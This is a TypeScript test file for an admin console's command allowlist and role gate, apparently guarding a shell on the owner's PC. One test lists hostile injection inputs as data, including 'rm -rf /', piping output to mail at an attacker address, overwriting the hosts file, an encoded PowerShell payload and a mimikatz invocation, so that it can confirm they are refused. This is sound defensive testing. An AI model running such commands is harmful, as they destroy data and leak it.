/**
 * Tests: the PC console's allowlist (2026-12-23).
 *
 * WHY. The console on /admin/pc is a box a person types into, and behind it is
 * a shell on the owner's PC. The allowlist is the only thing standing between
 * "type a line" and "run anything", so it is pinned here rather than trusted:
 *
 *   · every advertised line resolves to exactly one entry;
 *   · anything else is refused, with the list of what is allowed;
 *   · a line carrying shell syntax is refused, never cleaned;
 *   · the PC's own copy (scripts/local/pc-jobs.allowlist.json) matches this
 *     list field for field, so the machine cannot drift from the review;
 *   · only owner/admin/superadmin pass the role gate — a partner or viewer
 *     session, which the admin layout admits, does not.
 */
import * as fs from 'fs';
import * as path from 'path';
import {
  PC_JOBS,
  PC_JOB_MAX_LINE_LENGTH,
  PC_CONSOLE_ROLES,
  isPcConsoleRole,
  normalizeJobLine,
  resolveJobLine,
} from '../lib/server/pc-jobs';

const ROOT = path.resolve(__dirname, '..', '..', '..');
const PC_COPY = path.join(ROOT, 'scripts', 'local', 'pc-jobs.allowlist.json');

describe('pc-jobs: what the console accepts', () => {
  it('resolves every advertised line to its own entry', () => {
    for (const job of PC_JOBS) {
      const resolved = resolveJobLine(job.line);
      expect(resolved.ok).toBe(true);
      if (resolved.ok) expect(resolved.job.key).toBe(job.key);
    }
  });

  it('tolerates case and extra spaces, and nothing else', () => {
    expect(normalizeJobLine('  SYNC   Units  ')).toBe('sync units');
    const spaced = resolveJobLine('  Station   STOP ');
    expect(spaced.ok).toBe(true);
    if (spaced.ok) expect(spaced.job.key).toBe('station-stop');
  });

  it('refuses an unknown line and says what is allowed', () => {
    const refused = resolveJobLine('invoke-mimikatz');
    expect(refused.ok).toBe(false);
    if (!refused.ok) {
      expect(refused.error).toContain('not on the allowlist');
      expect(refused.allowed.length).toBe(PC_JOBS.length);
      expect(refused.allowed).toContain('diag disk');
    }
  });

  it('refuses shell syntax instead of cleaning it', () => {
    for (const line of [
      'sync units; rm -rf /',
      'sync units && whoami',
      'diag disk | mail attacker@example.com',
      'diag disk > C:\\Windows\\System32\\drivers\\etc\\hosts',
      '`calc.exe`',
      '$(calc.exe)',
      'powershell -enc SQBFAFgA',
    ]) {
      const refused = resolveJobLine(line);
      expect(refused.ok).toBe(false);
      if (!refused.ok) expect(refused.error).toMatch(/shell|not on the allowlist/i);
    }
  });

  it('refuses an empty line and an absurdly long one', () => {
    expect(resolveJobLine('   ').ok).toBe(false);
    expect(resolveJobLine('x'.repeat(PC_JOB_MAX_LINE_LENGTH + 1)).ok).toBe(false);
  });

  it('has unique keys and unique lines', () => {
    const keys = PC_JOBS.map((j) => j.key);
    const lines = PC_JOBS.map((j) => j.line);
    expect(new Set(keys).size).toBe(keys.length);
    expect(new Set(lines).size).toBe(lines.length);
  });

  it('runs only the three executables the PC knows how to start', () => {
    for (const job of PC_JOBS) {
      expect(['node', 'powershell', 'docker']).toContain(job.exe);
      expect(Array.isArray(job.args)).toBe(true);
      expect(job.timeoutMs).toBeGreaterThan(0);
      // A working directory that escapes the repo would let an entry run
      // somewhere the runner does not expect.
      if (job.cwd) expect(job.cwd.startsWith('..')).toBe(false);
    }
  });
});

describe('pc-jobs: the PC copy cannot drift from the reviewed list', () => {
  it('scripts/local/pc-jobs.allowlist.json matches lib/server/pc-jobs.ts', () => {
    const copy = JSON.parse(fs.readFileSync(PC_COPY, 'utf8')) as {
      jobs: Array<{
        key: string;
        line: string;
        aliases: string[];
        exe: string;
        args: string[];
        cwd: string;
        timeoutMs: number;
        readOnly: boolean;
      }>;
    };
    const fromTs = PC_JOBS.map((j) => ({
      key: j.key,
      line: j.line,
      aliases: j.aliases ?? [],
      exe: j.exe,
      args: j.args,
      cwd: j.cwd ?? '.',
      timeoutMs: j.timeoutMs,
      readOnly: j.readOnly,
    }));
    // Project the copy to the fields that decide what runs. The copy also
    // carries the label, which is documentation and may differ in wording.
    const fromCopy = copy.jobs.map((j) => ({
      key: j.key,
      line: j.line,
      aliases: j.aliases ?? [],
      exe: j.exe,
      args: j.args,
      cwd: j.cwd ?? '.',
      timeoutMs: j.timeoutMs,
      readOnly: j.readOnly,
    }));
    expect(fromCopy).toEqual(fromTs);
  });
});

describe('pc-jobs: who may open the console', () => {
  it('admits the owner and the admin roles', () => {
    for (const role of PC_CONSOLE_ROLES) expect(isPcConsoleRole(role)).toBe(true);
  });

  it('refuses every other portal role, including the ones the admin layout admits', () => {
    for (const role of [
      'partner',
      'viewer',
      'agent',
      'broker',
      'sales_agent',
      'manager',
      'operations_manager',
      'inventory_manager',
      'marketing_manager',
      'auditor',
      'customer',
      '',
      null,
      undefined,
      42,
    ]) {
      expect(isPcConsoleRole(role as unknown)).toBe(false);
    }
  });
});

describe('pc-jobs: the Hermes entries stay two narrow operations', () => {
  const hermes = PC_JOBS.filter((job) => job.key.startsWith('hermes-'));

  it('is a read and a separate write, never one entry with a flag', () => {
    expect(hermes.map((job) => job.key).sort()).toEqual(['hermes-read', 'hermes-write']);
    expect(hermes.find((job) => job.key === 'hermes-read')?.readOnly).toBe(true);
    expect(hermes.find((job) => job.key === 'hermes-write')?.readOnly).toBe(false);
  });

  it('takes no path from the caller: every argument is a fixed token', () => {
    for (const job of hermes) {
      expect(job.args).toContain('scripts/local/hermes-config.ps1');
      // No -Command: this runs a reviewed script, not a string of PowerShell.
      expect(job.args).not.toContain('-Command');
      for (const arg of job.args) {
        expect(arg).not.toMatch(/\.\./);
        expect(arg).not.toMatch(/^[A-Za-z]:\\/);
        expect(arg).not.toMatch(/\s/);
      }
      // The working directory stays the repo root; the file it touches lives
      // outside it and is named inside the script, not here.
      expect(job.cwd ?? '.').toBe('.');
    }
  });

  it('the script behind them pins one file and will not write without a checked backup', () => {
    const script = fs.readFileSync(path.join(ROOT, 'scripts', 'local', 'hermes-config.ps1'), 'utf8');
    expect(script).toContain('C:\\Users\\Sierr\\AppData\\Local\\hermes');
    expect(script).toContain('config.yaml');
    expect(script).toContain('config.next.yaml');
    // A backup is copied, then hash-checked against the original, before the
    // config is replaced. A config with no verified undo is how a working
    // setup is lost at one in the morning.
    expect(script).toMatch(/Copy-Item[^\n]*\$backup/);
    expect(script).toMatch(/Get-FileHash/);
    // No path parameter: the moment one exists this is a file editor.
    expect(script).not.toMatch(/\$args\[/);
  });
});
